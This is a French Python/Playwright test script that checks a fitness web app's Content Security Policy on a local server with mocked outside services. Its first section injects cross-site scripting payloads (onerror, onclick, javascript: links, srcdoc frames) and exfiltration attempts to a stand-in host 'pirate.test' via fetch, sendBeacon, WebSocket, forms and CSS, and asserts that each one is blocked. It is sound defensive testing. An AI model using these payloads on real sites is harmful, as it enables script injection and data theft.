# Règle de sécurité de la page (24/12/2026, build.py) : un code glissé dans une donnée ne s'exécute pas et ne peut rien envoyer ailleurs ;
# l'app, elle, marche partout sans rien demander d'interdit. Aucun vrai réseau : les services extérieurs sont imités.
# Lancer : cd dev && python3 build.py --pwa && PORT=8895 python3 testcsp.py      (DIST=<dossier> : autre version, pour montrer le défaut d'avant)
import asyncio, glob, json, os, re, socket, subprocess, sys, time
from urllib.parse import urlparse
D = os.path.dirname(os.path.abspath(__file__)); PORT = int(os.environ.get("PORT", "8895")); DIST = os.environ.get("DIST", D + "/dist"); BASE = f"http://127.0.0.1:{PORT}"; CHROME = (os.environ.get("CHROME") or "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome")
RES = {"ok": 0, "ko": 0}
def check(n, c, x=""):
  print(("OK   " if c else "FAIL ") + n + ("" if c or x == "" else f"  ({str(x)[:700]})"), flush=True); RES["ok" if c else "ko"] += 1
ECOUTE = "window.__v = []; document.addEventListener('securitypolicyviolation', e => __v.push(e.violatedDirective + ' ' + (e.blockedURI || '') + ' ' + (e.sample || ''))); localStorage.setItem('muscu_onb_hide', '1');"
async def main():
  with socket.socket() as k:
    if k.connect_ex(("127.0.0.1", PORT)) == 0: sys.exit(f"Port {PORT} déjà pris")
  srv = subprocess.Popen([sys.executable, "-m", "http.server", str(PORT), "--bind", "127.0.0.1"], cwd=DIST, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL); time.sleep(0.8)
  from playwright.async_api import async_playwright
  try:
    async with async_playwright() as p:
      b = await p.chromium.launch(executable_path=CHROME, args=["--no-sandbox", "--use-gl=swiftshader", "--enable-webgl"])
      sortis, errs = [], []
      async def page(path="/", w=390, sw="block"):
        ctx = await b.new_context(viewport={"width": w, "height": 844}, locale="fr-FR", service_workers=sw)
        async def route(r):
          u = r.request.url
          if u.startswith(BASE): return await r.continue_()
          sortis.append(u); h = {"Access-Control-Allow-Origin": "*", "Access-Control-Allow-Headers": "*"}
          if "free-exercise-db" in u: return await r.abort()
          await r.fulfill(status=200, headers=h, content_type="application/json", body="{}")
        await ctx.route(lambda u: u.startswith("http"), route); await ctx.add_init_script(ECOUTE)
        pg = await ctx.new_page(); pg.on("pageerror", lambda e: errs.append(str(e)[:300])); pg.on("websocket", lambda w: sortis.append(w.url)); await pg.goto(BASE + path); await pg.wait_for_timeout(700); return pg
      pg = await page()

      print("\n===== 1. un code glissé dans une donnée =====")
      async def essai(js, ms=250): await pg.evaluate("window.__pw = 0"); await pg.evaluate(js); await pg.wait_for_timeout(ms); return await pg.evaluate("window.__pw")
      Z = "const z = document.createElement('div'); document.body.appendChild(z); "
      check("image piégée (onerror=) : ne s'exécute pas", await essai(Z + "z.innerHTML = '<img src=x onerror=\"window.__pw=1\">'") == 0)
      check("bouton piégé (onclick=) : ne s'exécute pas", await essai(Z + "z.innerHTML = '<b onclick=\"window.__pw=1\">x</b>'; z.firstChild.click()") == 0)
      check("script ajouté dans la page : ne s'exécute pas", await essai("const s = document.createElement('script'); s.textContent = 'window.__pw=1'; document.body.appendChild(s)") == 0)
      check("cadre piégé (srcdoc) : ne s'exécute pas", await essai(Z + "z.innerHTML = '<iframe srcdoc=\"<script>parent.__pw=1</script>\"></iframe>'", 500) == 0)
      check("lien javascript: : ne s'exécute pas", await essai(Z + "z.innerHTML = '<a href=\"javascript:window.__pw=1\">x</a>'; z.firstChild.click()") == 0)
      sortis.clear(); await essai("const s = document.createElement('script'); s.src = 'https://pirate.test/a.js'; document.body.appendChild(s)")
      await essai("fetch('https://pirate.test/vol', { method: 'POST', body: 'x' }).catch(() => {}); new Image().src = 'https://pirate.test/i?d=x'; try { navigator.sendBeacon('https://pirate.test/b', 'x') } catch (e) {} ; try { new WebSocket('wss://pirate.test/w') } catch (e) {}")
      await essai(Z + "z.innerHTML = '<form action=\"https://pirate.test/f\" target=\"_blank\"><input name=a value=x></form><style>.q{background:url(https://pirate.test/css)}</style><i class=q>x</i><object data=\"https://pirate.test/o\"></object><iframe src=\"https://pirate.test/c\"></iframe>'; z.querySelector('form').submit()", 500)
      check("rien ne part vers un site inconnu (envoi, image, formulaire, style, cadre)", not [u for u in sortis if "pirate" in u], sortis)
      check("adresse de base changée : sans effet", await pg.evaluate("(() => { const x = document.createElement('base'); x.href = 'https://pirate.test/'; document.head.prepend(x); const r = new URL('a', document.baseURI).host; x.remove(); return r; })()") == f"127.0.0.1:{PORT}")

      print("\n===== 2. l'app ne demande rien d'interdit =====")
      await pg.context.close(); errs.clear(); sortis.clear(); pg = await page()
      await pg.evaluate("(0, eval)(" + json.dumps(open(D + "/demo_seed.js", encoding="utf-8").read()) + "); demoSeed()"); await pg.reload(); await pg.wait_for_timeout(900)
      rep = await pg.evaluate("""async () => { const e = [], on = new Set(), voir = n => document.querySelectorAll('*').forEach(x => { for (const a of x.attributes) if (/^on/i.test(a.name)) on.add(n + ' ' + a.name); });
        const tabs = [...new Set([...Object.keys(NAV_OF), 'today', 'home', 'profile', 'workout', 'program', 'fridge', 'progress', 'nutrition', 'recipes', 'coach'])];
        for (const t of tabs) { S.sheet = null; S.tab = t; try { render(); } catch (x) { e.push(t + ' ' + x.message); } voir(t); await new Promise(r => setTimeout(r, 90)); }
        S.tab = 'home'; render(); let n = 0;
        for (const f of [addSheet, moreSheet, bodyAtlasSheet, bodyRecoverySheet, checkinHistSheet, dailySheet, alSourcesSheet, weekSheet, donPlanSheet]) { try { openSheet(f); n++; voir(f.name); } catch (x) {} await new Promise(r => setTimeout(r, 90)); try { S.sheet = null; renderSheet(); } catch (x) {} }
        for (const id of ['bench_press', 'squat']) { try { ACT.exInfo ? ACT.exInfo({ dataset: { v: id } }) : 0; voir('fiche'); } catch (x) {} await new Promise(r => setTimeout(r, 200)); S.sheet = null; try { renderSheet(); } catch (x) {} }
        return { tabs: tabs.length, n, on: [...on], e }; }""")
      await pg.wait_for_timeout(600); v = await pg.evaluate("__v")
      check(f"{rep['tabs']} écrans et {rep['n']} feuilles ouverts : rien de bloqué", not v and rep["n"] >= 6, [v[:6], rep["n"]]); check("aucun code écrit dans le HTML des écrans", not rep["on"], rep["on"]); check("aucune erreur", not errs and not rep["e"], [errs[:3], rep["e"][:4]])
      src = [f"{os.path.basename(f)}:{i}" for f in glob.glob(D + "/src/*.js") for i, l in enumerate(open(f, encoding="utf-8"), 1) if re.search(r"""[\s"'`]on(click|error|load|change|input|toggle|submit|key\w+|pointer\w+|touch\w+)=["'\\$]""", l) and not l.strip().startswith("//")]
      check("ni dans le code source", not src, src[:8])
      check("graphiques, 3D et lecteur de code-barres chargés", await pg.evaluate("(async () => typeof Chart === 'function' && typeof THREE === 'object' && !!(await loadZXing()))()"))
      check("3D : le corps s'affiche", await pg.evaluate("(async () => { S.sheet = null; ACT.tab({ dataset: { v: 'home' } }); openSheet(bodyAtlasSheet); for (let i = 0; i < 60; i++) { if (document.querySelector('.sheet canvas')) return true; await new Promise(r => setTimeout(r, 150)); } return false; })()"))
      check("services utiles autorisés", await pg.evaluate("""(async () => { const r = []; for (const u of [CFG().url + '/rest/v1/docs', 'https://generativelanguage.googleapis.com/x', 'https://gen.pollinations.ai/image/x', 'https://world.openfoodfacts.org/x']) { try { r.push((await fetch(u)).ok); } catch (e) { r.push(u); } } return r; })()""") == [True] * 4)
      check("photo choisie, image fabriquée, son : autorisés", await pg.evaluate("""(async () => { const c = document.createElement('canvas'); c.width = c.height = 4; const bl = await new Promise(r => c.toBlob(r)), im = s => new Promise(r => { const i = new Image(); i.onload = () => r(true); i.onerror = () => r(false); i.src = s; }); return await im(URL.createObjectURL(bl)) && await im(c.toDataURL()); })()"""))
      check("image qui ne charge pas : retirée, avec son cadre si besoin", await pg.evaluate("""(async () => { S.sheet = null; renderSheet(); const z = document.createElement('div'); z.innerHTML = '<p><img src="nexiste-pas.jpg" data-imgko=""></p><figure><img src="nexiste-pas.jpg" data-imgko="parent"></figure>'; document.body.appendChild(z); await new Promise(r => setTimeout(r, 500)); const h = z.innerHTML; z.remove(); return h; })()""") == "<p></p>")
      m = await pg.evaluate("""(async () => { S.tab = 'today'; S.nMore = false; render(); const s = document.querySelector('.nmore summary'); if (!s) return 'pas de menu'; s.click(); await new Promise(r => setTimeout(r, 60)); const a = S.nMore; render(); const o = document.querySelector('.nmore').open; document.querySelector('.nmore summary').click(); await new Promise(r => setTimeout(r, 60)); return [a, o, S.nMore]; })()""")
      check("menu « ⋯ » du journal : s'ouvre, reste ouvert, se ferme", m == [True, True, False], m)
      check("rien de bloqué depuis", not await pg.evaluate("__v.filter(x => !/nexiste/.test(x))"), await pg.evaluate("__v"))
      ph = await page(w=1200); fr = [f for f in ph.frames if "inphone" in f.url]; check("format téléphone sur grand écran : l'app s'ouvre dans son cadre", bool(fr) and await fr[0].evaluate("!!document.querySelector('#nav button, #nav [data-act]')") and not await ph.evaluate("__v"), await ph.evaluate("__v"))
      sw = await page(sw="allow"); check("app installable (hors ligne)", await sw.evaluate("(async () => { const r = await Promise.race([navigator.serviceWorker.ready, new Promise(r => setTimeout(r, 15000))]); return !!r; })()") and not await sw.evaluate("__v"), await sw.evaluate("__v"))
      await sw.reload(); await sw.wait_for_timeout(500); await sw.context.set_offline(True); await sw.reload(); await sw.wait_for_timeout(700); check("rouverte sans internet : marche avec la même règle", await sw.evaluate("typeof ACT === 'object' && document.querySelector('#app').innerText.length > 50"))
      await b.close()
  finally: srv.terminate()
  print(f"\n{RES['ok']} OK, {RES['ko']} KO"); sys.exit(1 if RES["ko"] else 0)
asyncio.run(main())
